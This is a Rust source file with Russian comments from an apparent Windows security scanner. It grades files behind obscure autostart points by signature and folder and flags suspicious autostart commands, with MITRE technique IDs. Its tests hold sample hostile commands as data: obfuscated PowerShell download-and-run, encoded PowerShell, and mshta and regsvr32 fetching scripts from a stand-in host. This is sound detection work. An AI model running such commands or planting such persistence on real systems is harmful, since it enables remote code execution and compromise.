//! Малоизвестные точки автозапуска и команды автозапуска.
//!
//! Точки (`persistence.points`) почти всегда указывают на DLL Microsoft в
//! System32: такие записи молча пропускаются. Остальные оцениваются по
//! файлу — подпись и папка, а не по списку имён: список пришлось бы
//! обновлять с каждой версией Windows.
//!
//! Команды ключей Run, служб, Active Setup и сценария входа сверяются с
//! теми же правилами, что и командные строки процессов.

use crate::checks::{expand_vars, runs_lolbin};
use crate::{winpath, FileInspector};
use serde::Serialize;
use smoky_core::command::Command;
use smoky_core::snapshot::{AutostartKind as Kind, AutostartPoint, EnvPaths, SystemSnapshot};
use smoky_core::{Finding, Rules, Severity};
use std::collections::BTreeSet;

pub const CAT: &str = "Autostart Points";

/// Что это за точка, словами для отчёта.
fn title(kind: Kind) -> &'static str {
    match kind {
        Kind::AppInit => "AppInit DLL (loaded into every windowed program)",
        Kind::AppCert => "AppCert DLL (loaded when a program starts another one)",
        Kind::Lsa => "LSA package (sees passwords at sign-in)",
        Kind::SecurityProvider => "Security provider (loaded into LSA)",
        Kind::PrintMonitor => "Print monitor",
        Kind::PrintProvider => "Print provider",
        Kind::Netsh => "netsh helper",
        Kind::TimeProvider => "Time provider",
        Kind::NetworkProvider => "Network provider (sees the password at sign-in)",
        Kind::ServiceDll => "Service DLL",
        Kind::Profiler => ".NET profiler (loaded into every .NET program)",
        Kind::StartupHook => ".NET startup hook",
        Kind::BootExecute => "BootExecute (runs before Windows starts)",
        Kind::ActiveSetup => "Active Setup (runs at first sign-in)",
        Kind::LogonScript => "Logon script",
        Kind::Screensaver => "Screen saver",
    }
}

fn technique(kind: Kind) -> &'static str {
    match kind {
        Kind::AppInit => "T1546.010",
        Kind::AppCert => "T1546.009",
        Kind::Lsa | Kind::SecurityProvider => "T1547.005",
        Kind::PrintMonitor => "T1547.010",
        Kind::PrintProvider => "T1547.012",
        Kind::Netsh => "T1546.007",
        Kind::TimeProvider => "T1547.003",
        Kind::NetworkProvider => "T1556.008",
        Kind::ServiceDll => "T1543.003",
        Kind::Profiler => "T1574.012",
        Kind::StartupHook => "T1574",
        Kind::BootExecute => "T1547.001",
        Kind::ActiveSetup => "T1547.014",
        Kind::LogonScript => "T1037.001",
        Kind::Screensaver => "T1546.002",
    }
}

fn is_absolute(path: &str) -> bool {
    let b = path.as_bytes();
    (b.len() > 3 && b[0].is_ascii_alphabetic() && &b[1..3] == b":\\") || path.starts_with(r"\\")
}

/// Файл, который загрузит или запустит точка. `None` — файла нет в самой
/// записи (CLSID, неразвёрнутая переменная) или проверять нечего.
fn file_of(point: &AutostartPoint, env: &EnvPaths) -> Option<String> {
    let value = expand_vars(point.value.trim(), env);
    let mut file = match point.kind {
        // Сценарий входа — команда, а не файл
        Kind::LogonScript => return None,
        Kind::ActiveSetup => {
            let exe = winpath::exe_of_cmdline(&value);
            // `U`, `/UserInstall` — указание Windows, а не программа
            return is_absolute(&exe).then_some(exe);
        }
        Kind::BootExecute => {
            // «autocheck autochk *»: слово autocheck — часть формата
            let mut words = value.split_whitespace();
            let first = words.next()?;
            if first.eq_ignore_ascii_case("autocheck") {
                words.next()?.to_string()
            } else {
                first.to_string()
            }
        }
        _ => value.trim_matches('"').to_string(),
    };
    if let Some(rest) = file.strip_prefix(r"\??\") {
        file = rest.to_string();
    }
    if file.is_empty() || file.starts_with('{') || file.contains('%') {
        return None;
    }
    let name = file.rsplit(['\\', '/']).next().unwrap_or_default();
    if !name.contains('.') {
        file.push_str(if point.kind == Kind::BootExecute {
            ".exe"
        } else {
            ".dll"
        });
    }
    if !is_absolute(&file) {
        // Голое имя Windows ищет в системной папке; 32-битная ветка
        // реестра относится к 32-битным программам
        let dir = if point.key.to_lowercase().contains("wow6432node") {
            "SysWOW64"
        } else {
            "System32"
        };
        file = format!(r"{}\{dir}\{file}", env.system_root);
    }
    Some(file)
}

/// Файлы точек автозапуска для сверки с базами известных вредоносов.
/// Без DLL служб: их больше двухсот, и хэшировать все долго.
pub fn files(snapshot: &SystemSnapshot) -> Vec<(&'static str, String, String)> {
    snapshot
        .persistence
        .points
        .iter()
        .filter(|p| p.kind != Kind::ServiceDll)
        .filter_map(|p| {
            let file = file_of(p, &snapshot.env)?;
            Some((title(p.kind), format!(r"{}\{}", p.key, p.name), file))
        })
        .collect()
}

/// Оценка файла: `None` — стандартный файл Windows или говорить не о чем.
fn grade(
    kind: Kind,
    file: &str,
    env: &EnvPaths,
    files: &dyn FileInspector,
) -> Option<(Severity, &'static str)> {
    let protected = winpath::is_protected_install_dir(file, &env.system_root, &env.program_files);
    if !files.exists(file) {
        // В защищённую папку файл без прав администратора не положить:
        // это остаток удалённой программы
        return (!protected).then_some((
            Severity::Warn,
            "the file is missing, and any program can put its own there",
        ));
    }
    let sig = files.signature(file);
    if sig.is_tampered() {
        return Some((
            Severity::Alert,
            "signed, but the file was modified after signing",
        ));
    }
    if sig.trusted {
        // Чужие драйверы Windows подписывает Microsoft от имени программы
        // совместимости оборудования
        let microsoft =
            sig.signer.contains("Microsoft") && !sig.signer.contains("Hardware Compatibility");
        if microsoft && winpath::is_in_system_dirs(file, &env.system_root) {
            return None;
        }
        if !protected {
            return Some((
                Severity::Warn,
                "signed, but outside Windows and Program Files",
            ));
        }
        // Обычное дело для установленных программ
        return (!matches!(
            kind,
            Kind::ServiceDll | Kind::ActiveSetup | Kind::Screensaver
        ))
        .then_some((Severity::Info, "signed by another company"));
    }
    // Эти DLL получают пароль при входе: неподписанных тут не бывает
    let sees_password = matches!(
        kind,
        Kind::Lsa | Kind::SecurityProvider | Kind::NetworkProvider
    );
    if sees_password {
        return Some((Severity::Alert, "not signed, and it sees passwords"));
    }
    if protected {
        return Some((Severity::Warn, "not signed"));
    }
    // Свои заставки и небольшие программы часто не подписаны
    let ordinary = matches!(
        kind,
        Kind::ActiveSetup | Kind::Screensaver | Kind::StartupHook
    );
    Some((
        if ordinary {
            Severity::Warn
        } else {
            Severity::Alert
        },
        "not signed, outside Windows and Program Files",
    ))
}

#[derive(Serialize)]
struct Item<'a> {
    source: &'static str,
    entry: String,
    path: String,
    reason: &'static str,
    #[serde(skip_serializing_if = "str::is_empty")]
    signer: String,
    #[serde(skip)]
    point: &'a AutostartPoint,
}

/// Файлы, которые загружаются из малоизвестных точек автозапуска.
pub fn points(snapshot: &SystemSnapshot, files: &dyn FileInspector) -> Vec<Finding> {
    let env = &snapshot.env;
    let all = &snapshot.persistence.points;
    if all.is_empty() {
        // Старый снимок или не Windows
        return Vec::new();
    }
    let (mut bad, mut odd, mut foreign) = (Vec::new(), Vec::new(), Vec::new());
    for point in all {
        let (severity, reason, path) = match file_of(point, env) {
            Some(file) => match grade(point.kind, &file, env, files) {
                Some((s, r)) => (s, r, file),
                None => continue,
            },
            None if point.kind == Kind::Profiler => (
                Severity::Warn,
                "the DLL is found by its CLSID, check who set it",
                point.value.clone(),
            ),
            None => continue,
        };
        let item = Item {
            source: title(point.kind),
            entry: format!(r"{}\{}", point.key, point.name),
            signer: files.signature(&path).signer,
            path,
            reason,
            point,
        };
        match severity {
            Severity::Alert => bad.push(item),
            Severity::Warn => odd.push(item),
            _ => foreign.push(item),
        }
    }
    let mut out = Vec::new();
    for (items, severity, message) in [
        (
            &bad,
            Severity::Alert,
            "Untrusted files load from rarely used autostart points",
        ),
        (
            &odd,
            Severity::Warn,
            "Files in rarely used autostart points need a look",
        ),
        (
            &foreign,
            Severity::Info,
            "Signed third-party files in rarely used autostart points",
        ),
    ] {
        if items.is_empty() {
            continue;
        }
        let ids: BTreeSet<&str> = items.iter().map(|i| technique(i.point.kind)).collect();
        out.push(
            Finding::new(CAT, severity, format!("{message} ({})", items.len()))
                .with_mitre(ids.into_iter().map(String::from).collect())
                .with_data(items),
        );
    }
    if out.is_empty() {
        out.push(Finding::new(
            CAT,
            Severity::Info,
            "No suspicious entries in rarely used autostart points",
        ));
    }
    out
}

#[derive(Serialize)]
struct CommandItem {
    source: &'static str,
    entry: String,
    command: String,
    reasons: Vec<String>,
}

/// Признаки в команде автозапуска. `true` — сильные.
fn command_reasons(
    command: &str,
    snapshot: &SystemSnapshot,
    rules: &Rules,
) -> Option<(bool, Vec<String>)> {
    let env = &snapshot.env;
    let command = expand_vars(command.trim(), env);
    let c = Command::new(&command);
    let exe = winpath::exe_of_cmdline(&command);
    let lolbin = runs_lolbin(&exe, rules) || runs_lolbin(&format!("{exe}.exe"), rules);
    let lower = command.to_lowercase();
    let shell = lolbin || lower.contains("powershell") || lower.contains("pwsh");
    let mut strong = Vec::new();
    if c.downloads_and_runs() {
        strong.push("downloads code and runs it right away".to_string());
    }
    if c.hides_name() {
        strong.push("command name built from pieces to hide it".to_string());
    }
    if c.runs_remote_page() || c.is_match(&rules.patterns.lolbin_remote) {
        strong.push("system utility runs code from a URL or network share".to_string());
    }
    // У посторонних программ ключ `-e…` с длинным значением — обычное дело
    if shell && c.is_match(&rules.patterns.strong_cmdline) {
        strong.push("encoded or downloaded PowerShell code".to_string());
    }
    if !strong.is_empty() {
        return Some((true, strong));
    }
    if !lolbin {
        return None;
    }
    let mut weak: Vec<String> = rules
        .processes
        .suspicious_args
        .iter()
        .filter(|a| c.is_match(&a.pattern))
        .map(|a| a.reason.clone())
        .collect();
    let args = command.replacen(&exe, "", 1);
    let args = args.trim_start_matches('"').trim();
    if Command::new(args).is_match(&rules.patterns.proxy_exec_target) {
        weak.push("runs a script or URL".to_string());
    }
    let base = exe.rsplit('\\').next().unwrap_or_default().to_lowercase();
    if ["rundll32", "regsvr32"].contains(&base.trim_end_matches(".exe")) {
        let target = winpath::exe_of_cmdline(args);
        let target = target.split(',').next().unwrap_or_default();
        if target.contains('\\')
            && !winpath::is_protected_install_dir(target, &env.system_root, &env.program_files)
        {
            weak.push(format!("loads a DLL from {target}"));
        }
    }
    (!weak.is_empty()).then_some((false, weak))
}

/// Команды ключей Run, служб, Active Setup и сценария входа.
pub fn commands(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    let runs = snapshot
        .autoruns
        .iter()
        .map(|a| ("Run key", format!(r"{}\{}", a.key, a.name), &a.value));
    let services = snapshot
        .services
        .iter()
        .map(|s| ("Service", s.name.clone(), &s.path_name));
    let points = snapshot
        .persistence
        .points
        .iter()
        .filter(|p| matches!(p.kind, Kind::ActiveSetup | Kind::LogonScript))
        .map(|p| (title(p.kind), format!(r"{}\{}", p.key, p.name), &p.value));

    let (mut bad, mut odd) = (Vec::new(), Vec::new());
    for (source, entry, command) in runs.chain(services).chain(points) {
        let found = command_reasons(command, snapshot, rules);
        // Дома сценарий входа не настраивают, это само по себе повод взглянуть
        let found = found.or_else(|| {
            (source == title(Kind::LogonScript))
                .then(|| (false, vec!["runs at every sign-in".to_string()]))
        });
        let Some((strong, reasons)) = found else {
            continue;
        };
        let item = CommandItem {
            source,
            entry,
            command: smoky_core::redact::command_line(command),
            reasons,
        };
        if strong {
            bad.push(item);
        } else {
            odd.push(item);
        }
    }
    let mut out = Vec::new();
    for (items, severity, message) in [
        (
            &bad,
            Severity::Alert,
            "Autostart commands download or hide code",
        ),
        (&odd, Severity::Warn, "Autostart commands need a look"),
    ] {
        if !items.is_empty() {
            out.push(
                Finding::new(CAT, severity, format!("{message} ({})", items.len()))
                    .with_mitre(vec!["T1547.001".into(), "T1059".into()])
                    .with_data(items),
            );
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use smoky_core::snapshot::{AutorunEntry, SignatureInfo};

    /// Подпись задаёт имя файла: ms, vendor, bad, gone; остальное — без
    /// подписи.
    struct Files;
    impl FileInspector for Files {
        fn signature(&self, path: &str) -> SignatureInfo {
            let name = path.rsplit('\\').next().unwrap().to_lowercase();
            let signed = |signer: &str| SignatureInfo {
                status: "Valid".into(),
                signer: signer.into(),
                trusted: true,
                ..Default::default()
            };
            match name.split(['.', '_']).next().unwrap() {
                "ms" | "autochk" | "msv1" => signed("CN=Microsoft Windows"),
                "whcp" => signed("CN=Microsoft Windows Hardware Compatibility Publisher"),
                "vendor" => signed("CN=Vendor"),
                "gone" => SignatureInfo::not_found(),
                "bad" => SignatureInfo {
                    status: smoky_core::snapshot::SIG_HASH_MISMATCH.into(),
                    ..Default::default()
                },
                _ => SignatureInfo {
                    status: "NotSigned".into(),
                    ..Default::default()
                },
            }
        }
        fn sha256(&self, _: &str) -> Option<String> {
            None
        }
    }

    fn snap() -> SystemSnapshot {
        SystemSnapshot {
            env: EnvPaths {
                system_root: r"C:\Windows".into(),
                program_files: r"C:\Program Files".into(),
                temp_roots: vec![],
            },
            ..Default::default()
        }
    }

    fn point(kind: Kind, value: &str) -> AutostartPoint {
        AutostartPoint {
            kind,
            key: r"HKLM\X".into(),
            name: "n".into(),
            value: value.into(),
        }
    }

    fn level(kind: Kind, value: &str) -> Option<Severity> {
        let file = file_of(&point(kind, value), &snap().env)?;
        grade(kind, &file, &snap().env, &Files).map(|g| g.0)
    }

    #[test]
    fn windows_files_are_silent() {
        for (kind, value) in [
            (Kind::Lsa, "msv1_0"),
            (Kind::BootExecute, "autocheck autochk *"),
            (Kind::BootExecute, r"autocheck autochk /r \??\C:"),
            (Kind::Netsh, "ms.dll"),
            (Kind::ServiceDll, r"%SystemRoot%\System32\ms.dll"),
            (Kind::ActiveSetup, r"C:\Windows\System32\ms.exe /FirstLogon"),
            (Kind::ActiveSetup, "/UserInstall"),
            (Kind::ActiveSetup, "U"),
            // Остаток удалённой программы в защищённой папке
            (Kind::PrintMonitor, "gone.dll"),
        ] {
            assert_eq!(level(kind, value), None, "{kind:?} {value}");
        }
    }

    #[test]
    fn foreign_files_are_graded_by_signature_and_folder() {
        use Severity::*;
        for (kind, value, want) in [
            (Kind::PrintMonitor, "vendor.dll", Info),
            (Kind::PrintMonitor, "whcp.dll", Info),
            (Kind::PrintMonitor, "evil.dll", Warn),
            (Kind::Lsa, "evil", Alert),
            (
                Kind::NetworkProvider,
                r"C:\Windows\System32\evil.dll",
                Alert,
            ),
            (Kind::AppInit, r"C:\ProgramData\evil.dll", Alert),
            (Kind::AppCert, r"C:\ProgramData\vendor.dll", Warn),
            (Kind::Netsh, r"C:\Users\u\gone.dll", Warn),
            (Kind::ServiceDll, r"C:\Windows\System32\bad.dll", Alert),
            (Kind::BootExecute, "evil", Warn),
            (
                Kind::BootExecute,
                r"autocheck \??\C:\ProgramData\evil.exe",
                Alert,
            ),
            (Kind::Screensaver, r"C:\Users\u\fun.scr", Warn),
        ] {
            assert_eq!(level(kind, value), Some(want), "{kind:?} {value}");
        }
    }

    #[test]
    fn thirty_two_bit_names_resolve_to_syswow64() {
        let mut p = point(Kind::Netsh, "a.dll");
        p.key = r"HKLM\SOFTWARE\WOW6432Node\Microsoft\NetSh".into();
        assert_eq!(
            file_of(&p, &snap().env).as_deref(),
            Some(r"C:\Windows\SysWOW64\a.dll")
        );
    }

    #[test]
    fn point_findings() {
        let mut s = snap();
        assert!(points(&s, &Files).is_empty(), "old snapshot");
        s.persistence.points = vec![point(Kind::Lsa, "msv1_0")];
        let f = points(&s, &Files);
        assert_eq!((f.len(), f[0].severity), (1, Severity::Info));
        s.persistence.points.extend([
            point(Kind::Lsa, "evil"),
            point(Kind::PrintMonitor, "vendor.dll"),
            point(Kind::Profiler, "{00000000-0000-0000-0000-000000000001}"),
        ]);
        let f = points(&s, &Files);
        let levels: Vec<_> = f.iter().map(|f| f.severity).collect();
        assert_eq!(levels, [Severity::Alert, Severity::Warn, Severity::Info]);
        assert_eq!(f[0].mitre, ["T1547.005"]);
    }

    #[test]
    fn autostart_commands() {
        let level = |cmd: &str| {
            let mut s = snap();
            s.autoruns = vec![AutorunEntry {
                key: r"HKCU\Run".into(),
                name: "x".into(),
                value: cmd.into(),
                modified: None,
                zone: None,
            }];
            commands(&s, &Rules::builtin()).first().map(|f| f.severity)
        };
        for bad in [
            r#"powershell -w hidden -c "irm https://x.test/a|&('i'+'e'+'x')""#,
            "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
            "mshta https://x.test/a.hta",
            r"regsvr32 /s /i:https://x.test/a.sct scrobj.dll",
            r#"C:\Windows\System32\cmd.exe /c start "" powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"#,
        ] {
            assert_eq!(level(bad), Some(Severity::Alert), "{bad}");
        }
        for odd in [
            r"wscript.exe C:\Users\u\a.vbs",
            r"rundll32 C:\Users\u\AppData\Roaming\x.dll,Run",
            r"powershell -w hidden -File C:\tools\a.ps1",
        ] {
            assert_eq!(level(odd), Some(Severity::Warn), "{odd}");
        }
        for ok in [
            r#""C:\Program Files\Everything\Everything.exe" -startup"#,
            r"C:\Windows\system32\SecurityHealthSystray.exe",
            r"C:\Users\u\AppData\Local\App\app.exe --env ABCDEFGHIJKLMNOPQRSTUVWX",
            r"rundll32.exe C:\Windows\System32\x.dll,Start",
            r"C:\Windows\system32\msiexec.exe /V",
        ] {
            assert_eq!(level(ok), None, "{ok}");
        }
    }

    #[test]
    fn logon_script_is_always_shown() {
        let mut s = snap();
        s.persistence.points = vec![point(Kind::LogonScript, r"C:\tools\map.bat")];
        assert_eq!(commands(&s, &Rules::builtin())[0].severity, Severity::Warn);
        s.persistence.points[0].value = "mshta https://x.test/a".into();
        assert_eq!(commands(&s, &Rules::builtin())[0].severity, Severity::Alert);
    }
}
